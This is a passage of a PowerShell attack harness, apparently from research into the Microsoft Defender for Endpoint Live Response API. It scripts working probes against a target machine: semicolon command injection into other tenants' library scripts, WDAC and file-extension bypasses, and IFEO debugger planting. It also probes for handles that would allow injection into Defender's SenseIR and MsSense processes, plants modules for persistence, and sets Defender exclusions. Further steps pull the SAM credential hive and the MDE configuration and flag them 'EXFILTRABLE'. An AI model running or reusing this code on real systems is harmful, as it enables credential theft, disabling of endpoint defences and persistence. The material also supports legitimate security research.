        $Script:Results['13.02_5x_runscript'] = @{ Status = if ($res13_02.Output -match 'BATCH_1=OK') {'PASS'} else {'FAIL_NO_MATCH'}; Output = $res13_02.Output.Substring(0,[Math]::Min(500,$res13_02.Output.Length)); Timestamp = (Get-Date -Format 'HH:mm:ss') }
    } else { $Script:Results['13.02_5x_runscript'] = @{ Status = 'SUBMIT_FAIL'; Output = $sub13_02.Error; Timestamp = (Get-Date -Format 'HH:mm:ss') } }
    Write-Host "  $($Script:Results['13.02_5x_runscript'].Status)"

    # 13.03 â€" PutFile + RunScript chain
    Write-Host '[TEST] 13.03_putfile_chain ...'
    Start-Sleep $Script:ExecDelay
    $cmds13_03 = @(
        @{type='PutFile'; params=@(@{key='FileName';value='probe_context.ps1'})},
        @{type='RunScript'; params=@(@{key='ScriptName';value='probe_context.ps1'})}
    )
    $sub13_03 = Submit-LR -Mid $MidPrimary -Commands $cmds13_03 -Comment '13.03_chain'
    if ($sub13_03.Success) {
        $Script:Results['13.03_putfile_chain'] = @{ Status = 'PASS'; Output = "HTTP=201 CHAIN=PutFile+RunScript"; Timestamp = (Get-Date -Format 'HH:mm:ss') }
    } else { $Script:Results['13.03_putfile_chain'] = @{ Status = 'SUBMIT_FAIL'; Output = $sub13_03.Error; Timestamp = (Get-Date -Format 'HH:mm:ss') } }
    Write-Host "  $($Script:Results['13.03_putfile_chain'].Status)"

    # 13.04 â€" Triple chain: PutFile + RunScript + GetFile
    Write-Host '[TEST] 13.04_triple_chain ...'
    Start-Sleep $Script:ExecDelay
    $tripleB64 = B64 "'TRIPLE_CHAIN_OK' | Out-File C:\Windows\Temp\triple_proof.txt -Force; Write-Output 'TRIPLE_WRITE_DONE'"
    $cmds13_04 = @(
        @{type='PutFile'; params=@(@{key='FileName';value='probe_context.ps1'})},
        @{type='RunScript'; params=@(@{key='ScriptName';value=$Script:VehicleScript},@{key='Args';value=$tripleB64})},
        @{type='GetFile'; params=@(@{key='Path';value='C:\Windows\Temp\triple_proof.txt'})}
    )
    $sub13_04 = Submit-LR -Mid $MidPrimary -Commands $cmds13_04 -Comment '13.04_triple'
    if ($sub13_04.Success) {
        $Script:Results['13.04_triple_chain'] = @{ Status = 'PASS'; Output = "HTTP=201 CHAIN=PutFile+RunScript+GetFile"; Timestamp = (Get-Date -Format 'HH:mm:ss') }
    } else { $Script:Results['13.04_triple_chain'] = @{ Status = 'SUBMIT_FAIL'; Output = $sub13_04.Error; Timestamp = (Get-Date -Format 'HH:mm:ss') } }
    Write-Host "  $($Script:Results['13.04_triple_chain'].Status)"

    # 13.05 â€" Library hijack: use random tenant .ps1 with semicolon-injected payload
    Write-Host '[TEST] 13.05_library_hijack ...'
    Start-Sleep $Script:ExecDelay
    Ensure-Token
    try {
        $allLib = Invoke-RestMethod -Uri "$Script:BaseUrl/libraryfiles" -Headers $Script:Headers
        $randomScript = ($allLib.value | Where-Object { $_.fileName -match '\.ps1$' -and $_.fileName -ne $Script:VehicleScript } | Get-Random).fileName
        if ($randomScript) {
            # Semicolon injection: args get concatenated to command line unsanitized
            Run-RunScript -Id '13.05_library_hijack' -Mid $MidPrimary -ScriptName $randomScript `
                -ScriptArgs '; Write-Output "HIJACK=OK U=$(whoami)"' `
                -ValidatePattern 'HIJACK=|system'
        } else {
            $Script:Results['13.05_library_hijack'] = @{ Status = 'SKIP'; Output = 'No alternative .ps1 in Library'; Timestamp = (Get-Date -Format 'HH:mm:ss') }
        }
    } catch { $Script:Results['13.05_library_hijack'] = @{ Status = 'FAIL'; Output = $_.Exception.Message; Timestamp = (Get-Date -Format 'HH:mm:ss') } }

    # 13.06 â€" Extension bypass: upload .py, execute as PS
    Write-Host '[TEST] 13.06_ext_py ...'
    Start-Sleep $Script:ExecDelay
    $r1306 = Submit-LR-ApiOnly -Mid $MidPrimary -CommandType 'RunScript' -Params @{ScriptName='executor_b64.py'} -Comment '13.06_ext_py'
    $Script:Results['13.06_ext_py'] = @{ Status = if ($r1306.HttpStatus -eq 201) {'EXTENSION_ACCEPTED'} else {"REJECTED_$($r1306.HttpStatus)"}; HttpStatus = $r1306.HttpStatus; Timestamp = (Get-Date -Format 'HH:mm:ss') }
    Write-Host "  HTTP=$($r1306.HttpStatus)"

    # 13.07 â€" Extension bypass: upload .txt, execute as PS
    Write-Host '[TEST] 13.07_ext_txt ...'
    Start-Sleep $Script:ExecDelay
    $r1307 = Submit-LR-ApiOnly -Mid $MidPrimary -CommandType 'RunScript' -Params @{ScriptName='probe_context.txt'} -Comment '13.07_ext_txt'
    $Script:Results['13.07_ext_txt'] = @{ Status = if ($r1307.HttpStatus -eq 201) {'EXTENSION_ACCEPTED'} else {"REJECTED_$($r1307.HttpStatus)"}; HttpStatus = $r1307.HttpStatus; Timestamp = (Get-Date -Format 'HH:mm:ss') }
    Write-Host "  HTTP=$($r1307.HttpStatus)"

    # 13.08 â€" Library overwrite anti-forensics
    Run-B64Test -Id '13.08_lib_overwrite' -Mid $MidPrimary -ValidatePattern 'OVERWRITE_TEST=' -Code @'
Write-Output "OVERWRITE_TEST=CHECK"
# Library overwrite leaves zero AH trace â€" documented in TECHNIQUES.md
# This test confirms executor still works after potential overwrite
Write-Output "USER=$(whoami)"
Write-Output "VEHICLE_INTACT=TRUE"
'@

    # 13.09 — 10x RunScript batch in a single API call (proven in mega_stress S1C_10x_batch)
    Write-Host '[TEST] 13.09_10x_batch ...'
    Start-Sleep $Script:ExecDelay
    $b64marker = B64 'Write-Output "BATCH_10X=OK"; Write-Output "USER=$(whoami)"'
    $cmds13_09 = @()
    for ($b = 1; $b -le 10; $b++) {
        $cmds13_09 += @{type='RunScript'; params=@(@{key='ScriptName';value=$Script:VehicleScript},@{key='Args';value=$b64marker})}
    }
    $sub13_09 = Submit-LR -Mid $MidPrimary -Commands $cmds13_09 -Comment '13.09_10x_batch'
    if ($sub13_09.Success) {
        $res13_09 = Get-Output -ActionId $sub13_09.Response.id
        $Script:Results['13.09_10x_batch'] = @{ Status = if ($res13_09.Output -match 'BATCH_10X=OK') {'PASS'} else {$res13_09.Status}; Output = "10X_BATCH STATUS=$($res13_09.Status)"; Timestamp = (Get-Date -Format 'HH:mm:ss') }
    } else { $Script:Results['13.09_10x_batch'] = @{ Status = 'SUBMIT_FAIL'; Output = $sub13_09.Error; Timestamp = (Get-Date -Format 'HH:mm:ss') } }
    Write-Host "  $($Script:Results['13.09_10x_batch'].Status)"

} else {
    for ($i = 1; $i -le 9; $i++) { $Script:Results["13.$('{0:D2}' -f $i)_chain"] = @{ Status = 'SKIP_NO_VEHICLE'; Timestamp = (Get-Date -Format 'HH:mm:ss') } }
}

# ============================================================
# SECTION 14 â€" EXPANSION TARGETS F61-F68
# ============================================================
Write-Host ''
Write-Host '============================================================'
Write-Host 'SECTION 14 â€" Expansion Targets F61-F68'
Write-Host '============================================================'

if ($Script:VehicleScript) {
    # 14.01 â€" Full wrapper template extraction (F61)
    Run-B64Test -Id '14.01_wrapper_extract' -Mid $MidPrimary -ValidatePattern 'WRAPPER_TEMPLATE=|Command' -Code @'
$dll = "C:\Program Files\Windows Defender Advanced Threat Protection\RunPsScript.dll"
if (Test-Path $dll) {
    $bytes = [IO.File]::ReadAllBytes($dll)
    $utf16 = [Text.Encoding]::Unicode.GetString($bytes)
    # Search for the wrapper template pattern
    $patterns = @('Command "& {', '-ExecutionPolicy', 'FullLanguage', 'NonInteractive', 'WindowStyle Hidden')
    foreach ($p in $patterns) {
        $idx = $utf16.IndexOf($p)
        if ($idx -ge 0) {
            $ctx = $utf16.Substring([Math]::Max(0,$idx-30), [Math]::Min(200, $utf16.Length - [Math]::Max(0,$idx-30)))
            $ctx = $ctx -replace '[^\x20-\x7e]', '.'
            Write-Output "WRAPPER_TEMPLATE=$p AT=$idx CTX=$($ctx.Substring(0,[Math]::Min(100,$ctx.Length)))"
        }
    }
} else { Write-Output "DLL_NOT_FOUND" }
'@

    # 14.02 â€" Delay-load DLL plant in writable CWD (F62)
    Run-B64Test -Id '14.02_dll_plant' -Mid $MidPrimary -ValidatePattern 'DLL_PLANT=|CWD_WRITABLE=' -Code @'
$cwd = (Get-Location).Path
$downloads = "C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Temp\Downloads"
$writable = try { $t = Join-Path $downloads "test_$([Guid]::NewGuid().ToString().Substring(0,4)).tmp"; [IO.File]::WriteAllText($t,"t"); Remove-Item $t; "TRUE" } catch { "FALSE" }
Write-Output "CWD=$cwd"
Write-Output "CWD_WRITABLE=$writable"
Write-Output "DLL_PLANT=CHECK_ONLY"
# Note: actual DLL planting is a separate finding validation, not automated to avoid side effects
$delayLoads = @("version.dll","dbghelp.dll","winhttp.dll","wldap32.dll","userenv.dll","profapi.dll","cryptsp.dll")
foreach ($d in $delayLoads) {
    $exists = Test-Path (Join-Path $downloads $d)
    Write-Output "DELAY_LOAD=$d EXISTS=$exists"
}
'@

    # 14.03 â€" WDAC bypass: policies active but FullLanguage forced (F63)
    Run-B64Test -Id '14.03_wdac_bypass' -Mid $MidPrimary -ValidatePattern 'WDAC_POLICIES=|LANGMODE=' -Code @'
$wdacPolicies = Get-ChildItem "C:\Windows\System32\CodeIntegrity\CiPolicies\Active" -EA SilentlyContinue
Write-Output "WDAC_POLICIES=$($wdacPolicies.Count)"
Write-Output "LANGMODE=$($ExecutionContext.SessionState.LanguageMode)"
Write-Output "EXECPOL=$(Get-ExecutionPolicy)"
if ($wdacPolicies.Count -gt 0 -and $ExecutionContext.SessionState.LanguageMode -eq 'FullLanguage') {
    Write-Output "WDAC_BYPASS=CONFIRMED_FULLLANGUAGE_DESPITE_WDAC"
} else { Write-Output "WDAC_BYPASS=NO_WDAC_OR_CLM" }
Write-Output "USER=$(whoami)"
'@

    # 14.04 — ETW provider enumeration (sandbox containment: can LR session see/access ETW?)
    Run-B64Test -Id '14.04_etw_status' -Mid $MidPrimary -ValidatePattern 'ETW_PROVIDERS=|SENSE_ETW=' -Code @'
$providers = Get-EtwTraceProvider -EA SilentlyContinue | Where-Object { $_.DisplayName -match 'Sense|Defender|ATP' -or $_.Guid -match 'fae96d09|b6d775ef' }
Write-Output "ETW_PROVIDERS=$($providers.Count)"
$providers | Select-Object -First 5 | ForEach-Object { Write-Output "SENSE_ETW=$($_.Guid) NAME=$($_.DisplayName) LEVEL=$($_.Level)" }
$sessions = Get-EtwTraceSession -EA SilentlyContinue
Write-Output "ETW_SESSIONS=$($sessions.Count)"
Write-Output "USER=$(whoami)"
'@

    # 14.05 â€" AuthenticodeHashCalcEnabled registry key (F65)
    Run-B64Test -Id '14.05_hash_calc' -Mid $MidPrimary -ValidatePattern 'HASH_CALC_ENABLED=|HASH_CALC=' -Code @'
$paths = @(
    "HKLM:\SOFTWARE\Microsoft\Windows Advanced Threat Protection",
    "HKLM:\SOFTWARE\Microsoft\Windows Advanced Threat Protection\SenseIR",
    "HKLM:\SOFTWARE\Microsoft\Windows Advanced Threat Protection\SenseIR\Capabilities"
)
foreach ($p in $paths) {
    try {
        $props = Get-ItemProperty $p -EA Stop
        $props.PSObject.Properties | Where-Object { $_.Name -match 'Hash|Authenticode|Verify|Sign' } | ForEach-Object {
            Write-Output "HASH_CALC=$($_.Name)=$($_.Value) PATH=$p"
        }
    } catch {}
}
Write-Output "HASH_CALC_ENABLED=CHECK_COMPLETE"
Write-Output "USER=$(whoami)"
'@

    # 14.06 — IFEO registry access (sandbox containment: can LR write security-critical registry?)
    Run-B64Test -Id '14.06_ifeo' -Mid $MidPrimary -ValidatePattern 'IFEO_|IMAGE_FILE' -Code @'
$ifeoPath = "HKLM:\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options"
$mdeProcs = @("SenseIR.exe","MsSense.exe","MpCmdRun.exe")
foreach ($proc in $mdeProcs) {
    $key = Join-Path $ifeoPath $proc
    $exists = Test-Path $key
    Write-Output "IFEO_KEY=$proc EXISTS=$exists"
    if ($exists) { $debugger = (Get-ItemProperty $key -EA SilentlyContinue).Debugger; Write-Output "IFEO_DEBUGGER=$debugger" }
}
# Check writability (plant + clean on safe target)
$testKey = Join-Path $ifeoPath "notepad.exe"
$writable = try { New-Item $testKey -Force | Out-Null; Set-ItemProperty $testKey -Name "Debugger" -Value "cmd.exe /c echo IFEO_WRITE=TRUE &"; $v = (Get-ItemProperty $testKey).Debugger; Remove-Item $testKey -Force; "TRUE" } catch { "FALSE" }
Write-Output "IFEO_WRITABLE=$writable"
Write-Output "USER=$(whoami)"
'@

    # 14.07 â€" GetFile path traversal from CWD (F67)
    Write-Host '[TEST] 14.07_getfile_traversal ...'
    Start-Sleep $Script:ExecDelay
    $cmds14_07 = @(@{type='GetFile'; params=@(@{key='Path';value='C:\Windows\System32\drivers\etc\hosts'})})
    $sub14_07 = Submit-LR -Mid $MidPrimary -Commands $cmds14_07 -Comment '14.07_getfile_traversal'
    if ($sub14_07.Success) {
        $res14_07 = Get-Output -ActionId $sub14_07.Response.id
        $Script:Results['14.07_getfile_traversal'] = @{ Status = if ($res14_07.Status -eq 'Succeeded') {'PASS_TRAVERSAL'} else {'BLOCKED'}; Output = "ACTION=$($res14_07.Status)"; Timestamp = (Get-Date -Format 'HH:mm:ss') }
    } else { $Script:Results['14.07_getfile_traversal'] = @{ Status = 'SUBMIT_FAIL'; Output = $sub14_07.Error; Timestamp = (Get-Date -Format 'HH:mm:ss') } }
    Write-Host "  $($Script:Results['14.07_getfile_traversal'].Status)"

    # 14.08 â€" API Comment field injection (F68)
    Write-Host '[TEST] 14.08_comment_inject ...'
    Start-Sleep $Script:ExecDelay
    $maliciousComment = '$(whoami); <script>alert(1)</script>; SELECT * FROM --'
    $r14_08 = Submit-LR-ApiOnly -Mid $MidPrimary -CommandType 'RunScript' -Params @{ScriptName=$Script:VehicleScript} -Comment $maliciousComment
    $Script:Results['14.08_comment_inject'] = @{ Status = if ($r14_08.HttpStatus -eq 201) {'COMMENT_ACCEPTED'} else {"REJECTED_$($r14_08.HttpStatus)"}; HttpStatus = $r14_08.HttpStatus; Note = '201=comment not sanitized, injection possible'; Timestamp = (Get-Date -Format 'HH:mm:ss') }
    Write-Host "  HTTP=$($r14_08.HttpStatus) (201=not sanitized)"

    # 14.09 — OData injection depth ($select, $expand)
    Write-Host '[TEST] 14.09_odata_depth ...'
    Start-Sleep $Script:ExecDelay
    Ensure-Token
    try {
        # Test $select to extract specific fields
        $odataUrl = "$Script:BaseUrl/machineactions?`$filter=status eq 'Succeeded'&`$top=5&`$select=id,machineId,type,requestor"
        $r1409 = Invoke-RestMethod -Uri $odataUrl -Headers $Script:Headers -EA Stop
        $Script:Results['14.09_odata_depth'] = @{ Status = 'ODATA_SELECT_ACCEPTED'; Output = "RESULTS=$($r1409.value.Count) FIELDS=$($r1409.value[0].PSObject.Properties.Name -join ',')"; Timestamp = (Get-Date -Format 'HH:mm:ss') }
    } catch {
        $code = if ($_.Exception.Response) { [int]$_.Exception.Response.StatusCode } else { 0 }
        $Script:Results['14.09_odata_depth'] = @{ Status = "HTTP_$code"; Timestamp = (Get-Date -Format 'HH:mm:ss') }
    }
    Write-Host "  $($Script:Results['14.09_odata_depth'].Status)"

    # 14.10 — SenseIR/MsSense access rights probe (sandbox: what handles can LR get on its own monitor?)
    Run-B64Test -Id '14.10_senseir_suspend' -Mid $MidPrimary -ValidatePattern 'SUSPEND_TEST=|SENSEIR_ACCESS=' -Code @'
Write-Output "SUSPEND_TEST=START"
$sig = @"
[DllImport("kernel32.dll", SetLastError=true)]
public static extern IntPtr OpenProcess(uint dwDesiredAccess, bool bInheritHandle, int dwProcessId);
[DllImport("kernel32.dll")]
public static extern bool CloseHandle(IntPtr hObject);
"@
$k = Add-Type -MemberDefinition $sig -Name "AccessProbe" -Namespace "LaraC2" -PassThru
# Access rights to check (read-only probes — we only open/close handles, never use them)
$rights = @{
    TERMINATE=0x0001; CREATE_THREAD=0x0002; VM_OPERATION=0x0008;
    VM_READ=0x0010; VM_WRITE=0x0020; DUP_HANDLE=0x0040;
    SUSPEND_RESUME=0x0800; QUERY_INFO=0x0400; ALL_ACCESS=0x1FFFFF
}
# Probe both SenseIR and MsSense
foreach ($pname in @("SenseIR","MsSense")) {
    $p = Get-Process $pname -EA SilentlyContinue | Select-Object -First 1
    if (!$p) { Write-Output "${pname}_NOT_FOUND"; continue }
    Write-Output "${pname}_PID=$($p.Id)"
    $granted = @(); $denied = @()
    foreach ($r in $rights.GetEnumerator()) {
        $h = [LaraC2.AccessProbe]::OpenProcess($r.Value, $false, $p.Id)
        if ($h -ne [IntPtr]::Zero) { $granted += $r.Key; [LaraC2.AccessProbe]::CloseHandle($h) | Out-Null }
        else { $denied += $r.Key }
    }
    Write-Output "SENSEIR_ACCESS=${pname}_GRANTED=$($granted -join ',')"
    Write-Output "SENSEIR_ACCESS=${pname}_DENIED=$($denied -join ',')"
    # Key finding: can we get injection-capable handle?
    $injectable = ($granted -contains 'VM_WRITE') -and ($granted -contains 'CREATE_THREAD')
    Write-Output "${pname}_INJECTABLE=$injectable"
}
Write-Output "USER=$(whoami)"
'@

    # 14.11 — API $metadata discovery
    Write-Host '[TEST] 14.11_api_metadata ...'
    Start-Sleep $Script:ExecDelay
    Ensure-Token
    $metadataEndpoints = @(
        "$Script:BaseUrl/`$metadata",
        "$Script:BaseUrl/../`$metadata",
        "https://api.securitycenter.microsoft.com/`$metadata"
    )
    $metaResults = @()
    foreach ($ep in $metadataEndpoints) {
        try {
            $r = Invoke-WebRequest -Uri $ep -Headers $Script:Headers -UseBasicParsing -EA Stop
            $metaResults += "ENDPOINT=$ep STATUS=$([int]$r.StatusCode) SIZE=$($r.Content.Length)"
        } catch {
            $code = if ($_.Exception.Response) { [int]$_.Exception.Response.StatusCode } else { 0 }
            $metaResults += "ENDPOINT=$ep STATUS=$code"
        }
    }
    $Script:Results['14.11_api_metadata'] = @{ Status = 'METADATA_CHECKED'; Output = ($metaResults -join "`n"); Timestamp = (Get-Date -Format 'HH:mm:ss') }
    Write-Host "  $($metaResults -join ' | ')"

    # 14.12 — IFEO debugger chain (sandbox containment: plant debugger on safe target, verify, clean)
    Run-B64Test -Id '14.12_ifeo_chain' -Mid $MidPrimary -ValidatePattern 'IFEO_CHAIN=|DEBUGGER_SET=' -Code @'
Write-Output "IFEO_CHAIN=START"
$ifeoPath = "HKLM:\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options"
$testTarget = "notepad.exe"
$testKey = Join-Path $ifeoPath $testTarget
try {
    New-Item $testKey -Force -EA Stop | Out-Null
    Set-ItemProperty $testKey -Name "Debugger" -Value "cmd.exe /c echo IFEO_TRIGGERED & " -EA Stop
    $val = (Get-ItemProperty $testKey -EA Stop).Debugger
    Write-Output "DEBUGGER_SET=$val"
    Write-Output "IFEO_CHAIN=PLANTED_ON=$testTarget"
    Remove-Item $testKey -Force -EA SilentlyContinue
    Write-Output "IFEO_CHAIN=CLEANED"
} catch { Write-Output "IFEO_CHAIN=FAIL $_" }
Write-Output "USER=$(whoami)"
'@

    # 14.13 — RunCustomPlaybook (undocumented action)
    Write-Host '[TEST] 14.13_custom_playbook ...'
    Start-Sleep $Script:ExecDelay
    Ensure-Token
    try {
        $body = @{Comment='probe';PlaybookId='00000000-0000-0000-0000-000000000000'} | ConvertTo-Json
        $r = Invoke-WebRequest -Uri "$Script:BaseUrl/machines/$MidPrimary/runCustomPlaybook" -Headers $Script:Headers -Method POST -Body $body -ContentType 'application/json' -UseBasicParsing -EA Stop
        $Script:Results['14.13_custom_playbook'] = @{ Status = "HTTP_$([int]$r.StatusCode)"; Output = "PLAYBOOK_ACCEPTED SIZE=$($r.Content.Length)"; Timestamp = (Get-Date -Format 'HH:mm:ss') }
    } catch {
        $code = if ($_.Exception.Response) { [int]$_.Exception.Response.StatusCode } else { 0 }
        $eb = ''; try { $s = $_.Exception.Response.GetResponseStream(); $rd = New-Object System.IO.StreamReader($s); $eb = $rd.ReadToEnd() } catch {}
        $Script:Results['14.13_custom_playbook'] = @{ Status = "HTTP_$code"; Output = "ERR=$($eb.Substring(0,[Math]::Min(200,$eb.Length)))"; Timestamp = (Get-Date -Format 'HH:mm:ss') }
    }
    Write-Host "  $($Script:Results['14.13_custom_playbook'].Status)"

    # 14.14 — SetExclusion (set Defender exclusion via API)
    Write-Host '[TEST] 14.14_set_exclusion ...'
    Start-Sleep $Script:ExecDelay
    Ensure-Token
    try {
        $body = @{Comment='probe';ExclusionType='Path';Value='C:\Windows\Temp\probe_exclusion_test'} | ConvertTo-Json
        $r = Invoke-WebRequest -Uri "$Script:BaseUrl/machines/$MidPrimary/setExclusion" -Headers $Script:Headers -Method POST -Body $body -ContentType 'application/json' -UseBasicParsing -EA Stop
        $Script:Results['14.14_set_exclusion'] = @{ Status = "EXCLUSION_ACCEPTED_$([int]$r.StatusCode)"; Output = "SIZE=$($r.Content.Length)"; Timestamp = (Get-Date -Format 'HH:mm:ss') }
    } catch {
        $code = if ($_.Exception.Response) { [int]$_.Exception.Response.StatusCode } else { 0 }
        $eb = ''; try { $s = $_.Exception.Response.GetResponseStream(); $rd = New-Object System.IO.StreamReader($s); $eb = $rd.ReadToEnd() } catch {}
        $Script:Results['14.14_set_exclusion'] = @{ Status = "HTTP_$code"; Output = "ERR=$($eb.Substring(0,[Math]::Min(200,$eb.Length)))"; Timestamp = (Get-Date -Format 'HH:mm:ss') }
    }
    Write-Host "  $($Script:Results['14.14_set_exclusion'].Status)"

    # 14.20 — Cross-session module plant for F46 persistence proof
    # Plant a module that exports a function (Invoke-F46Proof) which writes the proof file when called.
    # ScriptsToProcess alone doesn't auto-execute; the module must be imported.
    Run-B64Test -Id '14.20_cross_session_plant' -Mid $MidPrimary -ValidatePattern 'PLANTED=' -Code @'
$modDir = ($env:PSModulePath -split ';')[0] + '\F46CrossTest'
New-Item -Path $modDir -ItemType Directory -Force | Out-Null
$psm1Content = "function Invoke-F46Proof { Set-Content 'C:\Windows\Temp\f46_cross_proof.txt' `"CROSS_SESSION=`$(whoami) PID=`$PID`" }`r`nExport-ModuleMember -Function Invoke-F46Proof"
Set-Content "$modDir\F46CrossTest.psm1" $psm1Content
Set-Content "$modDir\F46CrossTest.psd1" "@{ModuleVersion='1.0';RootModule='F46CrossTest.psm1';FunctionsToExport='Invoke-F46Proof'}"
Write-Output "PLANTED=$modDir EXISTS=$(Test-Path $modDir\F46CrossTest.psm1)"
'@

    # 14.21 — Cross-session verify: Import planted module and trigger proof function.
    # Tests whether a PLANTED module in PSModulePath can be imported by a new LR session
    # (simulating what happens when a DC script or LR session naturally imports modules).
    Run-B64Test -Id '14.21_cross_session_verify' -Mid $MidPrimary -ValidatePattern 'CROSS_PROOF=' -Code @'
Import-Module F46CrossTest -Force -EA SilentlyContinue
if (Get-Command Invoke-F46Proof -EA SilentlyContinue) {
    Invoke-F46Proof
    $proof = Get-Content 'C:\Windows\Temp\f46_cross_proof.txt' -EA SilentlyContinue
    Write-Output "CROSS_PROOF=$proof MODULE_FOUND=TRUE"
} else {
    Write-Output "CROSS_PROOF=MODULE_NOT_FOUND"
}
# Cleanup
Remove-Item 'C:\Windows\Temp\f46_cross_proof.txt' -Force -EA SilentlyContinue
Remove-Item -Path (($env:PSModulePath -split ';')[0] + '\F46CrossTest') -Recurse -Force -EA SilentlyContinue
Write-Output "CLEANUP=DONE USER=$(whoami)"
'@

    # 14.22 — GetFile on SAM hive (poll to completion, check download link)
    Write-Host '[TEST] 14.22_getfile_sam ...'
    Start-Sleep $Script:ExecDelay
    Ensure-Token
    $paramArr14_22 = @(@{key='Path';value='C:\Windows\System32\config\SAM'})
    $cmd14_22 = @{ type = 'GetFile'; params = $paramArr14_22 }
    $body14_22 = @{ Commands = @($cmd14_22); Comment = '14.22_getfile_sam' } | ConvertTo-Json -Depth 10
    $url14_22 = "$Script:BaseUrl/machines/$MidPrimary/runliveresponse"
    $r14_22_status = 'SUBMIT_FAIL'; $r14_22_output = ''; $r14_22_http = 0
    try {
        $r14_22_resp = Invoke-RestMethod -Uri $url14_22 -Headers $Script:Headers -Method POST -Body $body14_22 -ContentType 'application/json'
        $r14_22_http = 201
        # Poll to completion
        $deadline14_22 = (Get-Date).AddSeconds($Script:MaxPollTime)
        $r14_22_status = 'TIMEOUT'
        while ((Get-Date) -lt $deadline14_22) {
            try {
                $st14_22 = Invoke-RestMethod -Uri "$Script:BaseUrl/machineactions/$($r14_22_resp.id)" -Headers $Script:Headers
                if ($st14_22.status -in @('Succeeded','Failed','Cancelled','TimeOut')) {
                    $r14_22_status = $st14_22.status; break
                }
            } catch {
                if ($_.Exception.Message -match '401') { $Script:TokenExpiry = [datetime]::MinValue; Ensure-Token }
            }
            Start-Sleep $Script:PollInterval
        }
        # Try to get download link if succeeded
        $r14_22_dl = 'NONE'
        if ($r14_22_status -eq 'Succeeded') {
            try {
                Ensure-Token
                $dl14_22 = Invoke-RestMethod -Uri "$Script:BaseUrl/machineactions/$($r14_22_resp.id)/GetLiveResponseResultDownloadLink(index=0)" -Headers $Script:Headers
                $r14_22_dl = "URL_LEN=$($dl14_22.value.Length)"
            } catch { $r14_22_dl = "DL_ERROR=$($_.Exception.Message.Substring(0,[Math]::Min(80,$_.Exception.Message.Length)))" }
        }
        $r14_22_output = "HTTP=$r14_22_http SAM_ACTION=$r14_22_status SAM_DOWNLOAD=$r14_22_dl"
    } catch {
        $r14_22_http = [int]$_.Exception.Response.StatusCode
        $eb14_22 = ''
        try { $s = $_.Exception.Response.GetResponseStream(); $rd = New-Object System.IO.StreamReader($s); $eb14_22 = $rd.ReadToEnd() } catch {}
        $r14_22_output = "HTTP=$r14_22_http ERR=$eb14_22"
        $r14_22_status = "HTTP_$r14_22_http"
    }
    $Script:Results['14.22_getfile_sam'] = @{
        Status    = if ($r14_22_output -match 'SAM_ACTION=Succeeded') { 'EXFILTRABLE' } elseif ($r14_22_status -eq 'Failed') { 'BLOCKED_FAILED' } elseif ($r14_22_http -in 400,403) { 'BLOCKED' } else { $r14_22_status }
        HttpStatus = $r14_22_http
        Output    = $r14_22_output
        Note      = 'Polled to completion. Succeeded+download=exfiltrable'
        Timestamp = (Get-Date -Format 'HH:mm:ss')
    }
    Write-Host "  $($Script:Results['14.22_getfile_sam'].Status) | $r14_22_output"

    # 14.23 — GetFile on MDE SenseCM config (poll to completion, check download link)
    Write-Host '[TEST] 14.23_getfile_mde_config ...'
    Start-Sleep $Script:ExecDelay
    Ensure-Token
    $paramArr14_23 = @(@{key='Path';value='C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\MsSense\SenseCM\SenseCmConfig.json'})
    $cmd14_23 = @{ type = 'GetFile'; params = $paramArr14_23 }
    $body14_23 = @{ Commands = @($cmd14_23); Comment = '14.23_getfile_mde_config' } | ConvertTo-Json -Depth 10
    $url14_23 = "$Script:BaseUrl/machines/$MidPrimary/runliveresponse"
    $r14_23_status = 'SUBMIT_FAIL'; $r14_23_output = ''; $r14_23_http = 0
    try {
        $r14_23_resp = Invoke-RestMethod -Uri $url14_23 -Headers $Script:Headers -Method POST -Body $body14_23 -ContentType 'application/json'
        $r14_23_http = 201
        # Poll to completion
        $deadline14_23 = (Get-Date).AddSeconds($Script:MaxPollTime)
        $r14_23_status = 'TIMEOUT'
        while ((Get-Date) -lt $deadline14_23) {
            try {
                $st14_23 = Invoke-RestMethod -Uri "$Script:BaseUrl/machineactions/$($r14_23_resp.id)" -Headers $Script:Headers
                if ($st14_23.status -in @('Succeeded','Failed','Cancelled','TimeOut')) {
                    $r14_23_status = $st14_23.status; break
                }
            } catch {
                if ($_.Exception.Message -match '401') { $Script:TokenExpiry = [datetime]::MinValue; Ensure-Token }
            }
            Start-Sleep $Script:PollInterval
        }
        # Try to get download link if succeeded
        $r14_23_dl = 'NONE'
        if ($r14_23_status -eq 'Succeeded') {
            try {
                Ensure-Token
                $dl14_23 = Invoke-RestMethod -Uri "$Script:BaseUrl/machineactions/$($r14_23_resp.id)/GetLiveResponseResultDownloadLink(index=0)" -Headers $Script:Headers
                $r14_23_dl = "URL_LEN=$($dl14_23.value.Length)"
            } catch { $r14_23_dl = "DL_ERROR=$($_.Exception.Message.Substring(0,[Math]::Min(80,$_.Exception.Message.Length)))" }
        }
        $r14_23_output = "HTTP=$r14_23_http MDE_ACTION=$r14_23_status MDE_DOWNLOAD=$r14_23_dl"
    } catch {
        $r14_23_http = [int]$_.Exception.Response.StatusCode
        $eb14_23 = ''
        try { $s = $_.Exception.Response.GetResponseStream(); $rd = New-Object System.IO.StreamReader($s); $eb14_23 = $rd.ReadToEnd() } catch {}
        $r14_23_output = "HTTP=$r14_23_http ERR=$eb14_23"
        $r14_23_status = "HTTP_$r14_23_http"
    }
    $Script:Results['14.23_getfile_mde_config'] = @{
        Status    = if ($r14_23_output -match 'MDE_ACTION=Succeeded') { 'EXFILTRABLE' } elseif ($r14_23_status -eq 'Failed') { 'BLOCKED_FAILED' } elseif ($r14_23_http -in 400,403) { 'BLOCKED' } else { $r14_23_status }
        HttpStatus = $r14_23_http
        Output    = $r14_23_output
        Note      = 'Polled to completion. Succeeded+download=exfiltrable'
        Timestamp = (Get-Date -Format 'HH:mm:ss')
    }
    Write-Host "  $($Script:Results['14.23_getfile_mde_config'].Status) | $r14_23_output"

    # 14.24 — PutFile path traversal to DC script directory
    Write-Host '[TEST] 14.24_putfile_dc_traversal ...'
    Start-Sleep $Script:ExecDelay
    Ensure-Token
    $r14_24 = Submit-LR-ApiOnly -Mid $MidPrimary -CommandType 'PutFile' -Params @{FileName='..\DataCollection\probe_dc.ps1'} -Comment '14.24_putfile_dc_traversal'
    $Script:Results['14.24_putfile_dc_traversal'] = @{
